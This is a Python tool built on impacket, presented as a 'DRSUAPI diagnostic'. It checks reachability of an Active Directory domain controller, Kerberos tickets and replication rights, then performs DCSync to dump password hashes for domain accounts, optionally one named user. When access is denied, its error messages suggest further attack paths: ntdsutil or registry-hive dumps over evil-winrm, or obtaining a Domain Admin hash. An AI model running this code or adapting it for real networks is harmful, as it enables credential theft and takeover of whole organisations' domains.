#!/usr/bin/env python3
"""
drsuapi_diag.py — DRSUAPI over RPC Diagnostic & DCSync Tool

A layered diagnostic that tests each component of the DRSUAPI-over-TCP
stack independently, distinguishing network, RPC, Kerberos, and directory
authorization failures.  Optionally performs DCSync if all checks pass.

Layers tested:
  1. TCP → EPM (port 135) connectivity
  2. EPM → DRSUAPI endpoint resolution
  3. TCP → DRSUAPI dynamic port connectivity
  4. Kerberos ccache → ticket metadata validation
  5. RPC → SPNEGO/Kerberos authentication & interface bind
  6. DRSUAPI → DRSBind replication handle
  7. DRSUAPI → DRSCrackNames authorization check

Usage:
  export KRB5CCNAME=athena@HOST_DC01.MILLENNIUM.CORP@MILLENNIUM.CORP.ccache

  # Diagnostic only (no credential extraction)
  python3 drsuapi_diag.py DC01.MILLENNIUM.CORP -dc-ip 10.1.75.86 --diag

  # Full DCSync
  python3 drsuapi_diag.py DC01.MILLENNIUM.CORP -dc-ip 10.1.75.86

  # Single user
  python3 drsuapi_diag.py DC01.MILLENNIUM.CORP -dc-ip 10.1.75.86 \
      -just-dc-user 'MILLENNIUM/Administrator'

Requires: impacket >= 0.11, pycryptodome
"""

from __future__ import annotations

import argparse
import logging
import os
import socket
import sys
import traceback
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, List, Optional, Tuple

# ================================================================== #
#  Impacket imports with availability tracking                         #
# ================================================================== #

_IMPORT_ERRORS: list[tuple[str, str]] = []

try:
    from impacket.krb5.ccache import CCache
except ImportError as e:
    _IMPORT_ERRORS.append(("impacket.krb5.ccache", str(e)))
    CCache = None  # type: ignore[assignment,misc]

try:
    from impacket.dcerpc.v5 import transport, epm, samr
    from impacket.dcerpc.v5 import drsuapi
    from impacket.dcerpc.v5.dtypes import LPWSTR
    from impacket.dcerpc.v5.drsuapi import (
        MSRPC_UUID_DRSUAPI,
        DRS_EXTENSIONS_INT,
        DRS_EXT_GETCHGREQ_V6,
        DRS_EXT_GETCHGREPLY_V6,
        DRS_EXT_GETCHGREQ_V8,
        DRS_EXT_STRONG_ENCRYPTION,
        NULLGUID,
        NTDSAPI_CLIENT_GUID,
    )
    from impacket.dcerpc.v5.rpcrt import (
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
        RPC_C_AUTHN_GSS_NEGOTIATE,
    )

    _HAS_RPC = True
except ImportError as e:
    _IMPORT_ERRORS.append(("impacket.dcerpc.v5", str(e)))
    _HAS_RPC = False

try:
    from impacket.examples.secretsdump import NTDSHashes
    from impacket.examples.secretsdump import RemoteOperations as _BaseRemoteOps

    _HAS_NTDS = True
except ImportError as e:
    _IMPORT_ERRORS.append(("impacket.examples.secretsdump", str(e)))
    _HAS_NTDS = False
    NTDSHashes = None  # type: ignore[assignment,misc]
    _BaseRemoteOps = None  # type: ignore[assignment,misc]


# ================================================================== #
#  Data structures                                                     #
# ================================================================== #

class Status(Enum):
    PASS = "PASS"
    FAIL = "FAIL"
    SKIP = "SKIP"
    WARN = "WARN"


@dataclass
class CheckResult:
    """Outcome of a single diagnostic check."""

    name: str
    status: Status
    message: str
    detail: str = ""
    suggestion: str = ""

    def __str__(self) -> str:
        icon = {
            Status.PASS: "\033[32m✓\033[0m",
            Status.FAIL: "\033[31m✗\033[0m",
            Status.SKIP: "\033[90m–\033[0m",
            Status.WARN: "\033[33m!\033[0m",
        }[self.status]
        s = f"  {icon} {self.name}: {self.message}"
        if self.detail:
            for line in self.detail.splitlines():
                s += f"\n      {line}"
        if self.suggestion:
            s += f"\n    → {self.suggestion}"
        return s


@dataclass
class ConnectionState:
    """Mutable state accumulated across diagnostic checks."""

    drsuapi_binding: Optional[str] = None
    drsuapi_port: Optional[int] = None
    dc_ip: Optional[str] = None
    ccache: Any = None
    username: Optional[str] = None
    domain_upper: Optional[str] = None
    tgt: Optional[tuple] = None
    tgs: Optional[tuple] = None
    tgs_spn: Optional[str] = None
    rpc_transport: Any = None
    dce: Any = None
    drs_handle: Any = None
    dsa_guid: Any = None
    domain_dn: Optional[str] = None


# ================================================================== #
#  Diagnostic engine                                                   #
# ================================================================== #

class DRSUAPIDiag:
    """
    Layered DRSUAPI diagnostic.

    Tests each component of the DRSUAPI-over-TCP stack independently,
    accumulating state for optional reuse by the DCSync operation.
    """

    def __init__(
        self,
        dc_host: str,
        dc_ip: str,
        domain: str,
        timeout: int = 10,
    ):
        self.dc_host = dc_host
        self.dc_ip = dc_ip
        self.domain = domain
        self.timeout = timeout
        self.state = ConnectionState(dc_ip=dc_ip)
        self.results: List[CheckResult] = []
        self._log = logging.getLogger("drsuapi_diag")

    # -------------------------------------------------------------- #
    #  Check 1: TCP → EPM (port 135)                                  #
    # -------------------------------------------------------------- #
    def check_epm_tcp(self) -> CheckResult:
        name = "TCP → EPM (port 135)"
        try:
            sock = socket.create_connection(
                (self.dc_ip, 135), timeout=self.timeout
            )
            sock.close()
            return CheckResult(name, Status.PASS, f"Port 135 reachable on {self.dc_ip}")
        except socket.timeout:
            return CheckResult(
                name,
                Status.FAIL,
                f"Timeout connecting to {self.dc_ip}:135 ({self.timeout}s)",
                suggestion="Check firewall rules for the RPC endpoint mapper",
            )
        except OSError as e:
            return CheckResult(
                name,
                Status.FAIL,
                f"Cannot reach {self.dc_ip}:135",
                detail=str(e),
                suggestion="Verify DC IP and network connectivity",
            )

    # -------------------------------------------------------------- #
    #  Check 2: EPM → DRSUAPI endpoint                                #
    # -------------------------------------------------------------- #
    def check_epm_resolve(self) -> CheckResult:
        name = "EPM → DRSUAPI endpoint"
        if not _HAS_RPC:
            return CheckResult(name, Status.SKIP, "impacket RPC modules not available")

        try:
            binding = epm.hept_map(
                self.dc_ip,
                MSRPC_UUID_DRSUAPI,
                protocol="ncacn_ip_tcp",
            )
            self.state.drsuapi_binding = binding
            port_str = binding.split("[")[1].rstrip("]") if "[" in binding else "?"
            try:
                self.state.drsuapi_port = int(port_str)
            except ValueError:
                self.state.drsuapi_port = None
            return CheckResult(
                name,
                Status.PASS,
                f"Resolved: {binding}",
            )
        except Exception as e:
            return CheckResult(
                name,
                Status.FAIL,
                "EPM could not resolve DRSUAPI endpoint",
                detail=str(e),
                suggestion="DRSUAPI may not be registered or EPM is filtered",
            )

    # -------------------------------------------------------------- #
    #  Check 3: TCP → DRSUAPI dynamic port                            #
    # -------------------------------------------------------------- #
    def check_drsuapi_tcp(self) -> CheckResult:
        name = "TCP → DRSUAPI dynamic port"
        if self.state.drsuapi_port is None:
            return CheckResult(name, Status.SKIP, "No port to test (EPM step failed)")
        try:
            sock = socket.create_connection(
                (self.dc_ip, self.state.drsuapi_port), timeout=self.timeout
            )
            sock.close()
            return CheckResult(
                name,
                Status.PASS,
                f"Port {self.state.drsuapi_port} reachable on {self.dc_ip}",
            )
        except (socket.timeout, OSError) as e:
            return CheckResult(
                name,
                Status.FAIL,
                f"Cannot reach {self.dc_ip}:{self.state.drsuapi_port}",
                detail=str(e),
                suggestion="Dynamic RPC ports may be firewalled",
            )

    # -------------------------------------------------------------- #
    #  Check 4: Kerberos ccache                                        #
    # -------------------------------------------------------------- #
    def check_ccache(self) -> CheckResult:
        name = "Kerberos ccache"
        if CCache is None:
            return CheckResult(name, Status.SKIP, "impacket.krb5.ccache not available")

        ccname = os.environ.get("KRB5CCNAME")
        if not ccname:
            return CheckResult(
                name,
                Status.FAIL,
                "KRB5CCNAME not set",
                suggestion="export KRB5CCNAME=<your>.ccache",
            )
        if not os.path.isfile(ccname):
            return CheckResult(
                name,
                Status.FAIL,
                f"File not found: {ccname}",
            )

        try:
            ccache = CCache.loadFile(ccname)
        except Exception as e:
            return CheckResult(
                name,
                Status.FAIL,
                f"Cannot parse ccache",
                detail=str(e),
            )
        self.state.ccache = ccache

        # Client principal
        try:
            raw = ccache.principal.prettyPrint()
            principal = raw.decode("utf-8") if isinstance(raw, bytes) else raw
            self.state.username = principal.split("@")[0]
            self.state.domain_upper = self.domain.upper()
        except Exception as e:
            return CheckResult(
                name, Status.FAIL, "Cannot read principal", detail=str(e)
            )

        # Look for TGT
        tgt_spn = "krbtgt/%s@%s" % (self.state.domain_upper, self.state.domain_upper)
        cred = ccache.getCredential(tgt_spn)
        if cred is not None:
            self.state.tgt = cred.toTGT()
            return CheckResult(
                name,
                Status.PASS,
                f"TGT for {self.state.username}@{self.state.domain_upper}",
                detail=f"File: {ccname}",
            )

        # No TGT — look for HOST service ticket
        for spn in [
            "host/%s" % self.dc_host,
            "host/%s" % self.dc_host.upper(),
            "HOST/%s" % self.dc_host,
            "HOST/%s" % self.dc_host.upper(),
        ]:
            cred = ccache.getCredential(spn)
            if cred is not None:
                self.state.tgs = cred.toTGS(spn)
                self.state.tgs_spn = spn
                return CheckResult(
                    name,
                    Status.WARN,
                    f"No TGT — service ticket for {spn}",
                    detail=(
                        f"Client: {self.state.username}@{self.state.domain_upper}\n"
                        f"File: {ccname}\n"
                        f"S4U2Proxy tickets may lack DCSync authorization"
                    ),
                    suggestion=(
                        "If DRSBind fails with access denied, the delegated ticket "
                        "cannot perform DCSync. Use WinRM + ntdsutil instead."
                    ),
                )

        # Nothing usable — enumerate what IS in the ccache
        entries = []
        try:
            for c in ccache.credentials:
                srv = c.getServerPrincipal()
                if isinstance(srv, bytes):
                    srv = srv.decode("utf-8", errors="replace")
                entries.append(srv)
        except Exception:
            entries.append("(cannot enumerate)")

        return CheckResult(
            name,
            Status.FAIL,
            "No TGT or HOST service ticket found",
            detail="Entries in ccache:\n" + "\n".join(f"  {e}" for e in entries),
            suggestion=f"Need krbtgt/{self.state.domain_upper} or host/{self.dc_host}",
        )

    # -------------------------------------------------------------- #
    #  Check 5: RPC SPNEGO bind to DRSUAPI interface                   #
    # -------------------------------------------------------------- #
    def check_rpc_bind(self) -> CheckResult:
        name = "RPC → DRSUAPI interface bind"
        if self.state.drsuapi_binding is None:
            return CheckResult(name, Status.SKIP, "No binding (EPM failed)")
        if self.state.username is None:
            return CheckResult(name, Status.SKIP, "No credentials (ccache failed)")

        # Build transport
        try:
            rpc = transport.DCERPCTransportFactory(self.state.drsuapi_binding)
            rpc.setRemoteHost(self.dc_ip)
            rpc.setRemoteName(self.dc_host)
            rpc.set_kerberos(True, kdcHost=self.dc_ip)
            rpc.set_connect_timeout(self.timeout)
            rpc.set_credentials(
                self.state.username,
                "",
                self.domain,
                "",
                "",
                "",
                TGT=self.state.tgt,
                TGS=self.state.tgs,
            )
            self.state.rpc_transport = rpc
        except Exception as e:
            return CheckResult(
                name, Status.FAIL, "Transport setup failed", detail=str(e)
            )

        # Connect and bind
        try:
            dce = rpc.get_dce_rpc()
            dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
            dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)

            self._log.debug("TCP connect …")
            dce.connect()
            self._log.debug("RPC bind (SPNEGO) …")
            dce.bind(MSRPC_UUID_DRSUAPI)
            self.state.dce = dce
            return CheckResult(
                name,
                Status.PASS,
                "SPNEGO/Kerberos succeeded, DRSUAPI interface bound",
                detail="Auth: PKT_PRIVACY / GSS_NEGOTIATE",
            )
        except Exception as e:
            err = str(e)
            sugg = _diagnose_rpc_error(err)
            detail = err
            if self._log.isEnabledFor(logging.DEBUG):
                detail += "\n" + traceback.format_exc()
            return CheckResult(
                name, Status.FAIL, "RPC bind failed", detail=detail, suggestion=sugg
            )

    # -------------------------------------------------------------- #
    #  Check 6: DRSBind                                                #
    # -------------------------------------------------------------- #
    def check_drs_bind(self) -> CheckResult:
        name = "DRSUAPI → DRSBind"
        if self.state.dce is None:
            return CheckResult(name, Status.SKIP, "No RPC session (bind failed)")

        try:
            req = drsuapi.DRSBind()
            req["puuidClientDsa"] = NTDSAPI_CLIENT_GUID

            ext = DRS_EXTENSIONS_INT()
            ext["cb"] = 48
            ext["dwFlags"] = (
                DRS_EXT_GETCHGREQ_V6
                | DRS_EXT_GETCHGREPLY_V6
                | DRS_EXT_GETCHGREQ_V8
                | DRS_EXT_STRONG_ENCRYPTION
            )
            ext["SiteObjGuid"] = NULLGUID
            ext["Pid"] = 0
            ext["dwReplEpoch"] = 0
            ext["dwFlagsExt"] = 0
            ext["ConfigObjGUID"] = NULLGUID
            ext["dwExtCaps"] = 0xFFFFFFFF

            req["pextClient"]["cb"] = len(ext)
            req["pextClient"]["rgb"] = list(ext.getData())

            resp = self.state.dce.request(req)
            self.state.drs_handle = resp["phDrs"]

            cb = resp["ppextServer"]["cb"]
            srv_flags = 0
            if cb >= 28:
                rgb_data = resp["ppextServer"]["rgb"]
                if isinstance(rgb_data, (bytes, bytearray)):
                    raw = bytes(rgb_data[:cb])
                else:
                    buf = bytearray()
                    for item in rgb_data[:cb]:
                        if isinstance(item, int):
                            buf.append(item)
                        elif isinstance(item, (bytes, bytearray)):
                            buf.extend(item)
                        else:
                            buf.append(int(item) & 0xFF)
                    raw = bytes(buf)
                # DRS_EXTENSIONS_INT may have more fields than the server
                # sent (e.g. dwExtCaps absent when cb<52). Zero-pad so
                # the Structure parser never runs out of bytes.
                raw = raw.ljust(64, b"\x00")
                srv_ext = DRS_EXTENSIONS_INT(raw)
                self.state.dsa_guid = srv_ext["SiteObjGuid"]
                srv_flags = srv_ext["dwFlags"]
            else:
                self.state.dsa_guid = NULLGUID

            return CheckResult(
                name,
                Status.PASS,
                "Replication handle obtained",
                detail=f"Server flags: 0x{srv_flags:08X}, extension size: {cb}",
            )
        except Exception as e:
            err = str(e)
            sugg = ""
            if "access_denied" in err.lower():
                sugg = (
                    "DRSBind rejected the authenticated identity. "
                    "If using an S4U2Proxy ticket, the delegated token may lack "
                    "replication rights.\n"
                    "    Alternatives:\n"
                    "    1. evil-winrm → ntdsutil IFM → download ntds.dit + SYSTEM\n"
                    "    2. evil-winrm → reg save SAM/SYSTEM/SECURITY → download\n"
                    "    3. Obtain a TGT with the DA password or NT hash"
                )
            elif "ERROR_DS" in err:
                sugg = "DRSUAPI protocol error — check DC health"
            else:
                sugg = "Run with -debug for full traceback"
            detail = err
            if self._log.isEnabledFor(logging.DEBUG):
                detail += "\n" + traceback.format_exc()
            return CheckResult(name, Status.FAIL, "DRSBind failed", detail=detail, suggestion=sugg)

    # -------------------------------------------------------------- #
    #  Check 7: DRSCrackNames (proves replication access)              #
    # -------------------------------------------------------------- #
    def check_replication_rights(self) -> CheckResult:
        name = "DRSUAPI → DRSCrackNames"
        if self.state.drs_handle is None:
            return CheckResult(name, Status.SKIP, "No handle (DRSBind failed)")

        try:
            req = drsuapi.DRSCrackNames()
            req["hDrs"] = self.state.drs_handle
            req["dwInVersion"] = 1
            req["pmsgIn"]["tag"] = 1
            msg = req["pmsgIn"]["V1"]
            msg["formatOffered"] = drsuapi.DS_NAME_FORMAT.DS_NT4_ACCOUNT_NAME
            msg["formatDesired"] = drsuapi.DS_NAME_FORMAT.DS_FQDN_1779_NAME
            msg["cNames"] = 1
            netbios = self.domain.split(".")[0].upper()
            name_item = LPWSTR()
            name_item["Data"] = netbios + "\\\x00"
            msg["rpNames"].append(name_item)

            resp = self.state.dce.request(req)
            items = resp["pmsgOut"]["V1"]["pResult"]["rItems"]
            if len(items) == 0:
                return CheckResult(name, Status.WARN, "Empty result from DRSCrackNames")

            status_code = items[0]["status"]
            result_name = items[0]["pName"]
            if isinstance(result_name, bytes):
                result_name = result_name.decode("utf-8", errors="replace")
            result_name = result_name.rstrip("\x00")

            if status_code == 0:
                self.state.domain_dn = result_name
                return CheckResult(
                    name,
                    Status.PASS,
                    f"Domain DN: {result_name}",
                    detail="Replication rights confirmed",
                )
            return CheckResult(
                name,
                Status.WARN,
                f"DRSCrackNames status {status_code}",
                detail=f"Result: {result_name}",
            )
        except Exception as e:
            err = str(e)
            detail = err
            if self._log.isEnabledFor(logging.DEBUG):
                detail += "\n" + traceback.format_exc()
            return CheckResult(
                name,
                Status.FAIL,
                "DRSCrackNames failed",
                detail=detail,
                suggestion="May lack DS-Replication-Get-Changes / -All rights",
            )

    # -------------------------------------------------------------- #
    #  Run all diagnostics                                             #
    # -------------------------------------------------------------- #
    def run_diagnostics(self) -> List[CheckResult]:
        checks = [
            self.check_epm_tcp,
            self.check_epm_resolve,
            self.check_drsuapi_tcp,
            self.check_ccache,
            self.check_rpc_bind,
            self.check_drs_bind,
            self.check_replication_rights,
        ]
        for fn in checks:
            result = fn()
            self.results.append(result)
            if result.status == Status.FAIL:
                idx = checks.index(fn)
                for skip_fn in checks[idx + 1 :]:
                    self.results.append(
                        CheckResult(skip_fn.__name__, Status.SKIP, "Prior failure")
                    )
                break
        return self.results

    # -------------------------------------------------------------- #
    #  Cleanup                                                         #
    # -------------------------------------------------------------- #
    def cleanup(self) -> None:
        if self.state.drs_handle is not None and self.state.dce is not None:
            try:
                req = drsuapi.DRSUnbind()
                req["phDrs"] = self.state.drs_handle
                self.state.dce.request(req)
            except Exception as e:
                self._log.debug("DRSUnbind: %s", e)
            self.state.drs_handle = None

        if self.state.dce is not None:
            try:
                self.state.dce.disconnect()
            except Exception as e:
                self._log.debug("disconnect: %s", e)
            self.state.dce = None

    def __enter__(self) -> "DRSUAPIDiag":
        return self

    def __exit__(self, *exc: Any) -> None:
        self.cleanup()


# ================================================================== #
#  RemoteOperations subclass — inherits all NDR/DRSUAPI from impacket  #
# ================================================================== #

class RPCRemoteOps(_BaseRemoteOps):
    """
    Subclass of impacket's RemoteOperations that uses pre-established
    DRSUAPI-over-TCP and SAMR-over-TCP instead of SMB.

    All DRSGetNCChanges, DRSCrackNames, partial attribute set building,
    getDomainUsers, getDomainSid, etc. are INHERITED from impacket's own
    implementation — no reimplemented NDR structures or guessed field names.
    """

    def __init__(self, state: ConnectionState, domain: str, dc_host: str):
        super().__init__(None, True, kdcHost=state.dc_ip)

        # Inject pre-established DRSUAPI session
        self._RemoteOperations__drsr = state.dce
        self._RemoteOperations__hDrs = state.drs_handle
        self._RemoteOperations__NtdsDsaObjectGuid = (
            state.dsa_guid if state.dsa_guid else NULLGUID
        )
        self._RemoteOperations__domainDN = state.domain_dn

        self._state = state
        self._domain = domain
        self._dc_host = dc_host

    def connectDrsr(self, *args: Any, **kwargs: Any) -> None:
        pass  # Already connected via diagnostic checks

    def connectSamr(self, *args: Any, **kwargs: Any) -> None:
        """Connect to SAMR over TCP (bypasses SMB)."""
        log = logging.getLogger("drsuapi_diag")
        dc_ip = self._state.dc_ip
        try:
            samr_binding = epm.hept_map(
                dc_ip, samr.MSRPC_UUID_SAMR, protocol="ncacn_ip_tcp"
            )
            log.debug("SAMR endpoint: %s", samr_binding)

            rpc = transport.DCERPCTransportFactory(samr_binding)
            rpc.set_credentials(
                self._state.username or "", "", self._state.domain_upper or "",
                TGT=self._state.tgt, TGS=self._state.tgs,
            )
            rpc.setRemoteName(self._dc_host)
            rpc.setRemoteHost(dc_ip)
            rpc.set_kerberos(True, kdcHost=dc_ip)

            dce = rpc.get_dce_rpc()
            dce.set_auth_level(RPC_C_AUTHN_LEVEL_PKT_PRIVACY)
            dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)
            dce.connect()
            dce.bind(samr.MSRPC_UUID_SAMR)

            resp = samr.hSamrConnect(dce)
            server_handle = resp["ServerHandle"]

            resp = samr.hSamrEnumerateDomainsInSamServer(dce, server_handle)
            for dom in resp["Buffer"]["Buffer"]:
                dom_name = dom["Name"]
                if dom_name.lower() != "builtin":
                    resp2 = samr.hSamrLookupDomainInSamServer(
                        dce, server_handle, dom_name
                    )
                    domain_sid = resp2["DomainId"]
                    resp3 = samr.hSamrOpenDomain(
                        dce, server_handle, domainId=domain_sid
                    )
                    self._RemoteOperations__samr = dce
                    self._RemoteOperations__domainHandle = resp3["DomainHandle"]
                    self._RemoteOperations__domainSid = domain_sid.formatCanonical()
                    log.info("SAMR over TCP connected (domain: %s)", dom_name)
                    break
        except Exception as e:
            log.debug("SAMR over TCP failed: %s", e)
            log.info("SAMR unavailable — user enumeration may fail")

    def getDomainDN(self) -> str:
        dn = self._RemoteOperations__domainDN
        if dn:
            return dn
        self._RemoteOperations__domainDN = ",".join(
            f"DC={c}" for c in self._domain.split(".")
        )
        return self._RemoteOperations__domainDN

    def getDomainName(self) -> str:
        return self._domain

    def getServerName(self) -> str:
        return self._dc_host

    def getMachineNameAndDomain(self) -> Tuple[str, str]:
        return self._dc_host.split(".")[0], self._domain

    def getMachineKerberosSalt(self) -> str:
        return ""

    def getBootKey(self) -> bytes:
        return b""

    def finish(self, *args: Any, **kwargs: Any) -> None:
        pass  # Cleanup owned by DRSUAPIDiag


# ================================================================== #
#  Helpers                                                             #
# ================================================================== #

def _diagnose_rpc_error(err: str) -> str:
    """Return a suggestion based on the RPC error string."""
    if "KDC_ERR_PREAUTH_FAILED" in err:
        return (
            "Kerberos pre-auth failed — the ccache ticket is not being used. "
            "Verify KRB5CCNAME contains a TGT or HOST service ticket."
        )
    if "rpc_s_access_denied" in err or "access_denied" in err.lower():
        return (
            "RPC interface rejected authentication. Possible causes:\n"
            "    - SPNEGO exchange failed (bad ticket or session key)\n"
            "    - Ticket SPN doesn't match the server's expectation\n"
            "    - PKT_PRIVACY encryption could not be established\n"
            "    - S4U2Proxy ticket session key incompatible with RPC signing\n"
            "    Run with -debug to see the full SPNEGO exchange."
        )
    if "KRB_AP_ERR" in err:
        return "Ticket may be expired, for the wrong service, or encrypted with the wrong key."
    if "timeout" in err.lower():
        return "Connection timed out — check network and firewall."
    return "Run with -debug for full traceback."


def _print_report(results: List[CheckResult]) -> None:
    """Pretty-print the diagnostic results."""
    passed = sum(1 for r in results if r.status == Status.PASS)
    failed = sum(1 for r in results if r.status == Status.FAIL)
    warns = sum(1 for r in results if r.status == Status.WARN)
    total = len(results)

    print("\n╔══════════════════════════════════════════════════════╗")
    print("║           DRSUAPI Diagnostic Report                 ║")
    print("╚══════════════════════════════════════════════════════╝\n")

    for r in results:
        print(str(r))

    summary_color = "\033[32m" if failed == 0 else "\033[31m"
    print(
        f"\n  {summary_color}Result: {passed}/{total} passed, "
        f"{failed} failed, {warns} warnings\033[0m\n"
    )


# ================================================================== #
#  DCSync operation                                                    #
# ================================================================== #

def run_dcsync(
    diag: DRSUAPIDiag,
    just_user: Optional[str] = None,
    just_ntlm: bool = False,
    history: bool = False,
    pwd_last_set: bool = False,
    user_status: bool = False,
    output_file: Optional[str] = None,
) -> None:
    """Perform DCSync using the established DRSBind session."""
    if not _HAS_NTDS:
        logging.error("NTDSHashes not available — install impacket")
        return

    ops = RPCRemoteOps(diag.state, diag.domain, diag.dc_host)

    log = logging.getLogger("drsuapi_diag")
    log.debug("Domain DN for DCSync: %s", ops.getDomainDN())
    log.debug("DSA GUID: %s", diag.state.dsa_guid)
    log.debug("DRS handle: %s", diag.state.drs_handle is not None)

    out = output_file if output_file is not None else ""
    dumper = NTDSHashes(
        None,
        None,
        isRemote=True,
        history=history,
        noLMHash=True,
        remoteOps=ops,
        useVSSMethod=False,
        justNTLM=just_ntlm,
        pwdLastSet=pwd_last_set,
        resumeSession=None,
        outputFileName=out,
        justUser=just_user,
        printUserStatus=user_status,
    )

    logging.info("Replicating credentials via DRSGetNCChanges …")
    try:
        dumper.dump()
    except Exception as e:
        err = str(e)
        if "ERROR_DS_DRA_BAD_DN" in err:
            logging.error(
                "Bad DN — if using -just-dc-user, try DOMAIN/username format"
            )
        elif "STATUS_ACCESS_DENIED" in err or "access_denied" in err.lower():
            logging.error(
                "Access denied during replication — the ticket may lack "
                "DS-Replication-Get-Changes-All rights"
            )
        else:
            raise
    finally:
        dumper.finish()


# ================================================================== #
#  CLI                                                                 #
# ================================================================== #

BANNER = r"""
    ___  ___  ___   ___  _
   |   \| _ \/ __| |   \(_)__ _ __ _
   | |) |   /\__ \ | |) | / _` / _` |
   |___/|_|_\|___/ |___/|_\__,_\__, |
                                |___/
   DRSUAPI over RPC — Diagnostic & DCSync
"""


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="DRSUAPI diagnostic and DCSync over pure RPC (no SMB)",
    )
    p.add_argument("target", help="DC FQDN, e.g. DC01.MILLENNIUM.CORP")
    p.add_argument("-dc-ip", dest="dc_ip", help="DC IP address")
    p.add_argument(
        "-domain", help="AD domain (default: derived from target hostname)"
    )
    p.add_argument(
        "-timeout",
        type=int,
        default=10,
        help="TCP timeout in seconds (default: 10)",
    )

    mode = p.add_argument_group("mode")
    mode.add_argument(
        "--diag",
        action="store_true",
        help="Diagnostic only — no credential extraction",
    )

    dump = p.add_argument_group("dump options")
    dump.add_argument(
        "-just-dc-user", dest="just_user", metavar="USER",
        help="Single user, e.g. MILLENNIUM/Administrator",
    )
    dump.add_argument(
        "-just-dc-ntlm", dest="just_ntlm", action="store_true",
        help="NTLM hashes only",
    )
    dump.add_argument("-history", action="store_true", help="Include hash history")
    dump.add_argument(
        "-pwd-last-set", dest="pwd_last_set", action="store_true",
        help="Show pwdLastSet",
    )
    dump.add_argument(
        "-user-status", dest="user_status", action="store_true",
        help="Show account status",
    )
    dump.add_argument(
        "-outputfile", dest="output_file", metavar="BASE",
        help="Output filename base",
    )
    p.add_argument("-debug", action="store_true", help="Enable debug logging")
    return p


def main() -> None:
    print(BANNER)
    args = build_parser().parse_args()

    logging.basicConfig(
        format="[%(levelname)s] %(message)s",
        level=logging.DEBUG if args.debug else logging.INFO,
    )

    if _IMPORT_ERRORS:
        for mod, err in _IMPORT_ERRORS:
            logging.error("Import failed: %s — %s", mod, err)
        if not _HAS_RPC:
            logging.error("Cannot proceed without impacket RPC modules")
            sys.exit(1)

    # Resolve domain
    domain = args.domain
    if not domain:
        parts = args.target.split(".")
        if len(parts) >= 3:
            domain = ".".join(parts[1:])
        else:
            logging.error(
                "Cannot derive domain from '%s' — use -domain", args.target
            )
            sys.exit(1)

    dc_ip = args.dc_ip or args.target

    # Run diagnostics
    with DRSUAPIDiag(args.target, dc_ip, domain, timeout=args.timeout) as diag:
        results = diag.run_diagnostics()
        _print_report(results)

        all_passed = all(
            r.status in (Status.PASS, Status.WARN, Status.SKIP) for r in results
        )
        any_failed = any(r.status == Status.FAIL for r in results)

        if any_failed:
            sys.exit(1)

        if args.diag:
            logging.info("Diagnostic mode — skipping credential extraction")
            sys.exit(0)

        if not all_passed:
            logging.error("Diagnostics did not pass — aborting dump")
            sys.exit(1)

        if diag.state.drs_handle is None:
            logging.error("No DRSBind handle — cannot proceed")
            sys.exit(1)

        # DCSync
        try:
            run_dcsync(
                diag,
                just_user=args.just_user,
                just_ntlm=args.just_ntlm,
                history=args.history,
                pwd_last_set=args.pwd_last_set,
                user_status=args.user_status,
                output_file=args.output_file,
            )
        except KeyboardInterrupt:
            logging.warning("Interrupted")
            sys.exit(130)
        except Exception as e:
            logging.error("DCSync failed: %s", e)
            if args.debug:
                traceback.print_exc()
            sys.exit(1)

    logging.info("Done")


if __name__ == "__main__":
    main()

